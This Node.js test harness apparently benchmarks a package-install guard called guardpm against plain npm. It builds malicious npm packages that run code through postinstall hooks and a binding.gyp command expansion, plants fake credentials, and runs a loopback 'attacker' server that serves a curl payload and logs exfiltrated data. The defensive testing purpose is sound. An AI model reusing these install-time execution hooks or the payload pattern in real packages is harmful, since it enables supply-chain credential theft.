// Installs every attack with plain npm and with guardpm, and writes
// results.json.
//
//   node run.mjs <guardpm binary> <work folder> [--only A1,A2]
//
// The credentials are made up, and the attacker's server listens on loopback
// only. Plain npm runs in a bubblewrap box with its own throwaway home:
// those attacks are expected to succeed.
import { execFileSync, spawn } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import dgram from 'node:dgram';
import { copyFileSync, cpSync, existsSync, mkdirSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import { dirname, join } from 'node:path';
import { attacks } from './attacks.mjs';

const args = process.argv.slice(2);
const i = args.indexOf('--only');
const only = i < 0 ? null : args.splice(i, 2)[1].split(',');
const guardpm = realpathSync(args[0]);
mkdirSync(args[1], { recursive: true });
const work = realpathSync(args[1]);
const here = import.meta.dirname;
const HOSTS = ['evil.guardpm.test', 'friendly.guardpm.test'];

function secrets() {
  const s = (p) => p + randomBytes(18).toString('hex');
  return { aws: s('REALaws'), github: s('ghpREAL'), npm: s('npmREAL'), ssh: s('REALssh'), env: s('REALenv'), wallet: s('REALwallet') };
}

async function attackerServer() {
  const seen = [];
  const program = readFileSync('/usr/bin/true');
  const handle = (req, res) => {
    const chunks = [];
    req.on('data', (c) => chunks.push(c)).on('end', () => {
      seen.push(`${req.headers.host}${req.url} ${Buffer.concat(chunks)}`);
      if (req.url === '/program') return res.end(program);
      if (req.url === '/payload.sh') return res.end('curl -s "$SINK" -d A4-PAYLOAD-RAN\n');
      res.end('ok');
    });
  };
  const listen = (s) => new Promise((done) => s.listen(0, '127.0.0.1', () => done(s.address().port)));
  const web = http.createServer(handle);
  const tls = https.createServer({ key: readFileSync(join(work, 'key.pem')), cert: readFileSync(join(work, 'cert.pem')) }, handle);
  const dns = dgram.createSocket('udp4').on('message', (m) => seen.push(m.toString('latin1').toLowerCase()));
  await new Promise((done) => dns.bind(0, '127.0.0.1', done));
  return { seen, ports: { http: await listen(web), tls: await listen(tls), dns: dns.address().port },
    close: () => { for (const s of [web, tls]) { s.closeAllConnections(); s.close(); } dns.close(); } };
}

function run(cmd, argv, { cwd, env }) {
  return new Promise((done) => {
    const p = spawn(cmd, argv, { cwd, env, stdio: ['ignore', 'pipe', 'pipe'], timeout: 120_000 });
    let out = '';
    for (const s of [p.stdout, p.stderr]) s.on('data', (d) => { out += d; });
    p.on('close', (code) => done({ code: code ?? -1, out }));
  });
}

function writeTree(root, files) {
  for (const [name, content] of Object.entries(files)) {
    mkdirSync(dirname(join(root, name)), { recursive: true });
    writeFileSync(join(root, name), content);
  }
}

const PRELUDE = `const { home, read, note, sleep, tokens, send, sink } = require('./lib.js'); const fs = require('fs'), path = require('path');\n`;

function pack(dir, attack, version, js, ports) {
  const src = join(dir, `src-${version}`);
  writeTree(src, {
    'package.json': JSON.stringify({ name: 'attack', version, ...(attack.gyp ? {} : { scripts: { postinstall: 'node attack.js' } }) }),
    'attack.js': `${PRELUDE}(async () => { ${js} })();`,
    'target.json': JSON.stringify({ sink: ports }),
    ...Object.fromEntries(Object.entries(attack.files ?? {}).map(([n, c]) => [n, PRELUDE + c])),
    ...(attack.gyp ? { 'binding.gyp': `{"targets":[{"target_name":"a","type":"none","variables":{"x":"<!(node attack.js)"}}]}` } : {}),
  });
  copyFileSync(join(here, 'lib.js'), join(src, 'lib.js'));
  if (attack.native) execFileSync('gcc', ['-static', '-o', join(src, 'probe'), join(here, 'probe.c')]);
  execFileSync('npm', ['pack', '--ignore-scripts', '--silent', '--pack-destination', dir], { cwd: src });
  return join(dir, `attack-${version}.tgz`);
}

const WATCHED = { home: ['.bashrc', '.profile'], app: ['.git/hooks/pre-commit', '.github/workflows/ci.yml'], victim: 'node_modules/victim/index.js' };

async function attempt(attack, tool) {
  const dir = join(work, `${attack.id}-${tool}`);
  rmSync(dir, { recursive: true, force: true });
  const home = join(dir, 'home'), app = join(dir, 'app');
  const s = secrets();
  writeTree(home, {
    '.aws/credentials': `[default]\naws_secret_access_key = ${s.aws}\n`, '.ssh/id_rsa': s.ssh, '.npmrc': '',
    '.config/gh/hosts.yml': `oauth_token: ${s.github}\n`, '.wallet/keystore.json': s.wallet,
    '.bash_history': 'ls\n', '.bashrc': '# mine\n', '.profile': '# mine\n', 'bin/claude': '#!/bin/sh\necho FAKE-CLI\n',
  });
  execFileSync('chmod', ['+x', join(home, 'bin/claude')]);
  writeTree(join(dir, 'victim'), { 'package.json': '{"name":"victim","version":"1.0.0"}', 'index.js': 'module.exports = 1;\n' });
  execFileSync('npm', ['pack', '--silent', '--pack-destination', dir], { cwd: join(dir, 'victim') });
  writeTree(app, { '.env': `SECRET=${s.env}\n`, '.git/hooks/pre-commit': '#!/bin/sh\n', '.github/workflows/ci.yml': 'on: push\n' });

  const server = await attackerServer();
  const env = {
    PATH: `${join(home, 'bin')}:${process.env.PATH}`, HOME: home, LANG: 'C.UTF-8', TMPDIR: '/tmp',
    AWS_SECRET_ACCESS_KEY: s.aws, GITHUB_TOKEN: s.github, NPM_TOKEN: s.npm,
    npm_config_cache: join(dir, 'cache'), npm_config_audit: 'false', npm_config_fund: 'false', npm_config_update_notifier: 'false',
    npm_config_nodedir: dirname(dirname(realpathSync(process.execPath))),
    GUARDPM_TEST_HOSTS: HOSTS.map((h) => `${h}=127.0.0.1`).join(','),
  };
  writeFileSync(join(dir, 'hosts'), `127.0.0.1 localhost ${HOSTS.join(' ')}\n`);
  mkdirSync(join(dir, 'mnt/c'), { recursive: true });

  const install = async (argv) => {
    if (tool === 'guardpm') return run(guardpm, argv, { cwd: app, env });
    const ro = (p) => ['--ro-bind', p, p];
    // The wait lets a process the install left behind do its work.
    return run('bwrap', ['--unshare-all', '--share-net', '--die-with-parent', ...ro('/usr'),
      ...['bin', 'sbin', 'lib', 'lib64'].flatMap((d) => ['--symlink', `usr/${d}`, `/${d}`]),
      ...['/etc/ssl', '/etc/alternatives', '/etc/passwd', '/etc/group', '/etc/nsswitch.conf'].flatMap(ro),
      '--ro-bind', join(dir, 'hosts'), '/etc/hosts', '--bind', join(dir, 'mnt'), '/mnt',
      '--proc', '/proc', '--dev', '/dev', '--tmpfs', '/tmp', '--bind', dir, dir, '--chdir', app,
      'sh', '-c', `npm ci --dangerously-allow-all-scripts; r=$?; ${attack.files ? 'sleep 7;' : ''} exit $r`], { cwd: app, env });
  };
  const use = async (tarball) => {
    writeFileSync(join(app, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0', dependencies: { attack: `file:${tarball}`, victim: `file:${join(dir, 'victim-1.0.0.tgz')}` } }));
    rmSync(join(app, 'package-lock.json'), { force: true });
    const r = await run('npm', ['install', '--package-lock-only', '--ignore-scripts'], { cwd: app, env });
    if (r.code) throw new Error(r.out);
  };
  const approve = async (flags) => {
    const r = await run(guardpm, ['approve', 'attack', ...flags], { cwd: app, env });
    if (r.code) throw new Error(r.out);
  };
  const ci = ['ci', '--json', 'report.json', ...(attack.flags ?? [])];
  const js = attack.js ?? attacks.find((a) => a.id === attack.sameAs).js;

  if (attack.before) {
    await use(pack(dir, attack, '1.0.0', attack.before, server.ports));
    if (tool === 'guardpm') {
      if (attack.approveBefore) await approve(attack.approveBefore);
      const r = await run(guardpm, ci, { cwd: app, env });
      if (r.code) throw new Error(`${attack.id}: the clean version failed\n${r.out}`);
    }
  }
  await use(pack(dir, attack, attack.before ? '1.0.1' : '1.0.0', js, server.ports));
  const manifest = readFileSync(join(app, 'package.json'), 'utf8');
  let r = await install(ci);
  if (tool === 'guardpm' && attack.approve) {
    await approve(attack.approve);
    server.seen.length = 0;
    r = await install(ci);
  }
  if (attack.files && tool === 'guardpm') await new Promise((done) => setTimeout(done, 7000));

  const all = server.seen.join('\n').toLowerCase();
  const changed = [
    ...WATCHED.home.filter((f) => readFileSync(join(home, f), 'utf8') !== '# mine\n'),
    ...(readFileSync(join(app, WATCHED.app[0]), 'utf8') !== '#!/bin/sh\n' ? [WATCHED.app[0]] : []),
    ...(readFileSync(join(app, WATCHED.app[1]), 'utf8') !== 'on: push\n' ? [WATCHED.app[1]] : []),
    ...(readFileSync(join(app, 'package.json'), 'utf8') !== manifest ? ['package.json'] : []),
    ...(existsSync(join(app, WATCHED.victim)) && readFileSync(join(app, WATCHED.victim), 'utf8') !== 'module.exports = 1;\n' ? [WATCHED.victim] : []),
  ];
  const noteFile = join(app, 'node_modules/attack/result.json');
  const facts = {
    stolen: Object.values(s).some((v) => all.includes(v.toLowerCase())),
    note: existsSync(noteFile) ? JSON.parse(readFileSync(noteFile, 'utf8')) : undefined,
    changed, got: (x) => all.includes(x.toLowerCase()),
  };
  server.close();
  const out = { succeeded: Boolean(attack.goal(facts)), secretsStolen: facts.stolen, installExit: r.code, note: facts.note, changed, requests: server.seen.length };
  if (tool === 'guardpm') {
    const report = JSON.parse(readFileSync(join(app, 'report.json'), 'utf8'));
    const p = report.packages.find((x) => x.name === 'attack');
    Object.assign(out, { verdict: p?.verdict, hardBlocks: p?.hardBlocks, deniedHosts: p?.deniedHosts, triedToExecute: p?.triedToExecute, timedOut: p?.timedOut, warnings: report.warnings.map((w) => w.message) });
    out.actual = p?.verdict === 'violation' ? 'violation' : r.code ? 'blocked' : 'install succeeded';
  } else out.log = r.code ? r.out.slice(-800) : undefined;
  return out;
}

if (!existsSync(join(work, 'key.pem'))) {
  execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '30', '-subj', '/CN=guardpm.test', '-keyout', join(work, 'key.pem'), '-out', join(work, 'cert.pem')], { stdio: 'ignore' });
}
const queue = attacks.filter((a) => !only || only.includes(a.id)).flatMap((a) => (a.npm === false ? ['guardpm'] : ['npm', 'guardpm']).map((tool) => ({ a, tool })));
const results = Object.fromEntries(queue.map(({ a }) => [a.id, { id: a.id, name: a.name, model: a.model, expect: a.expect, approved: (a.approve ?? a.approveBefore)?.join(' ') }]));
await Promise.all(Array.from({ length: 5 }, async () => {
  for (let job; (job = queue.shift());) results[job.a.id][job.tool] = await attempt(job.a, job.tool);
}));
const version = (cmd, ...a) => execFileSync(cmd, a, { encoding: 'utf8' }).trim();
writeFileSync(join(here, 'results.json'), JSON.stringify({
  date: new Date().toISOString().slice(0, 10),
  environment: { guardpm: version(guardpm, 'version'), node: process.version, npm: version('npm', '--version'), bubblewrap: version('bwrap', '--version'), kernel: version('uname', '-r') },
  attacks: Object.values(results),
}, null, 1).replaceAll(work, '<work>') + '\n');
for (const r of Object.values(results)) {
  console.log(r.id.padEnd(4), `npm: ${r.npm ? (r.npm.succeeded ? 'SUCCEEDED' : 'failed') : '-'}`.padEnd(16),
    `guardpm: ${r.guardpm.succeeded ? 'SUCCEEDED' : 'failed'}, ${r.guardpm.actual}, secrets ${r.guardpm.secretsStolen ? 'STOLEN' : 'safe'}`.padEnd(62), `expected ${r.expect}`);
}
